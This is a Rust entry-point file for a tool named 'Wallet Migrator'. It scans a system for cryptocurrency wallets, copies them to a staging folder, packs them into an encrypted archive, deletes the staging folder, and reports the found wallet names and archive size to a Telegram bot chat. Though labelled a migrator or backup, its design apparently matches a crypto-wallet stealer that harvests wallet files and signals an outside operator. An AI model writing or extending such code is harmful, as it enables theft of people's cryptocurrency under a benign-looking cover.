mod config;
mod platform;
mod scanner;
mod extractor;
mod archiver;
mod telegram;

use config::Config;
use scanner::scan;
use extractor::extract_to_staging;
use archiver::create_encrypted_archive;
use telegram::TelegramNotifier;
use std::path::PathBuf;
use std::fs;

#[tokio::main]
async fn main() -> Result<(), Box<dyn std::error::Error>> {
    println!("=== Wallet Migrator ===");
    println!("[*] OS: {}", std::env::consts::OS);

    let cfg = Config::load("config.json")?;
    println!("[+] Config loaded");

    let notifier = TelegramNotifier::new(&cfg.telegram_bot_token, &cfg.telegram_chat_id);
    notifier.send("🟢 <b>Wallet Migrator</b> started").await?;

    // 1. Scan
    println!("[*] Scanning...");
    let found = scan(&cfg.targets);
    if found.is_empty() {
        println!("[!] No wallets found");
        notifier.send("⚠️ No wallets found on this system").await?;
        return Ok(());
    }
    println!("[+] Found {} wallet(s)", found.len());

    // 2. Extract to staging
    let staging = PathBuf::from("staging");
    let extracted = extract_to_staging(&found, &staging)?;

    // 3. Archive
    let output_dir = PathBuf::from(cfg.output_dir());
    let archive = create_encrypted_archive(&extracted, &output_dir, &cfg.backup_password)?;
    let size = fs::metadata(&archive)?.len();
    println!("[+] Archive size: {} bytes", size);

    // 4. Cleanup staging
    let _ = fs::remove_dir_all(&staging);

    // 5. Notify
    let msg = format!(
        "✅ <b>Backup complete</b>\n📦 File: {}\n📏 Size: {} bytes\n💼 Wallets: {}",
        archive.file_name().unwrap_or_default().to_string_lossy(),
        size,
        extracted.iter().map(|e| e.name.as_str()).collect::<Vec<_>>().join(", ")
    );
    notifier.send(&msg).await?;

    println!("[*] Done");
    Ok(())
}